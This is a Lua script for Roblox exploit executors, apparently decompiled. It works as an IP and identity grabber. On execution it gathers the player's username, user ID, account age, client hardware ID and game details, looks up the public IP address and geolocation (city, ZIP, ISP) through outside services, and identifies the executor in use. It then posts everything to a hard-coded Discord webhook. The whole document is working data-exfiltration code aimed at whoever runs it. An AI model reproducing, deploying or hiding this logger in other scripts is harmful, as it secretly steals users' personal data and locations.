
local _LocalPlayer = game:GetService('Players').LocalPlayer
local _HttpService = game:GetService('HttpService')
local _DisplayName = game.Players.LocalPlayer.DisplayName
local _Name = game.Players.LocalPlayer.Name
local _UserId = game.Players.LocalPlayer.UserId
local _RobloxLocaleId = game.LocalizationService.RobloxLocaleId
local _httpsv4identme = game:HttpGet('https://v4.ident.me/')
local v8 = _HttpService:JSONDecode(game:HttpGet('http://ip-api.com/json'))
local v9, v10, v11 = ipairs({
    'query',
    'country',
    'regionName',
    'city',
    'zip',
    'isp',
    'org',
    'as',
})
local v12 = {}

while true do
    local v13

    v11, v13 = v9(v10, v11)

    if v11 == nil then
        break
    end
    if v8[v13] then
        v12[v13] = v8[v13]
    end
end

local v14, v15, v16 = pairs(v12)
local v17 = ''

while true do
    local v18

    v16, v18 = v14(v15, v16)

    if v16 == nil then
        break
    end

    v17 = v17 .. '**' .. v16 .. ':** ' .. v18 .. '\n'
end

local v19 = game:GetService('RbxAnalyticsService'):GetClientId()
local _AccountAge = _LocalPlayer.AccountAge
local v21 = string.sub(tostring(_LocalPlayer.MembershipType), 21)
local v22 = 'Roblox.GameLauncher.joinGameInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
local _Name2 = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name
local v24 = syn and not is_sirhurt_closure and (not pebc_execute and 'Synapse X') or (secure_load and 'Sentinel' or pebc_execute and 'ProtoSmasher' or (KRNL_LOADED and 'Krnl' or is_sirhurt_closure and 'SirHurt')) or (identifyexecutor():find('ScriptWare') and 'Script-Ware' or 'Shitty Exploit')
local v25 = _HttpService:JSONEncode({
    avatar_url = 'https://i.imgur.com/oBPXx0D.png',
    content = '',
    embeds = {
        {
            author = {
                name = '( Someone Executed The Script )',
                url = 'https://roblox.com',
            },
            description = '__[Player Info](https://www.roblox.com/users/' .. _UserId .. ')__\n' .. '**Display Name:** ' .. _DisplayName .. '\n' .. '**Username:** ' .. _Name .. '\n' .. '**User Id:** ' .. _UserId .. '\n' .. '**MembershipType:** ' .. v21 .. '\n' .. '**AccountAge:** ' .. _AccountAge .. '\n' .. '**Country:** ' .. _RobloxLocaleId .. '\n' .. '**IP:** ' .. _httpsv4identme .. '\n' .. '**Hwid:** ' .. v19 .. '\n' .. '**Date:** ' .. tostring(os.date('%m/%d/%Y')) .. '\n' .. '**Time:** ' .. tostring(os.date('%X')) .. '\n\n' .. '__[Game Info](https://www.roblox.com/games/' .. game.PlaceId .. ')__\n' .. '**Game:** ' .. _Name2 .. '\n' .. '**Game Id**: ' .. game.PlaceId .. '\n' .. '**Exploit:** ' .. v24 .. '\n\n' .. '**IP Information:**\n' .. v17 .. '\n' .. '**JobId:**\n```' .. v22 .. '```',
            type = 'rich',
            color = tonumber(15924992),
            thumbnail = {
                url = 'https://www.roblox.com/headshot-thumbnail/image?userId=' .. game.Players.LocalPlayer.UserId .. '&width=150&height=150&format=png',
            },
        },
    },
});

(http_request or request or (HttpPost or syn.request))({
    Url = 'https://discord.com/api/webhooks/1303021465418993754/KZvqJPlXkpJr7s3keDE57dNe0HL9JzxWGoEOS87mBg84lnUVo3yu_12ZL4xeqd4PrjHk',
    Body = v25,
    Method = 'POST',
    Headers = {
        ['content-type'] = 'application/json',
    },
})
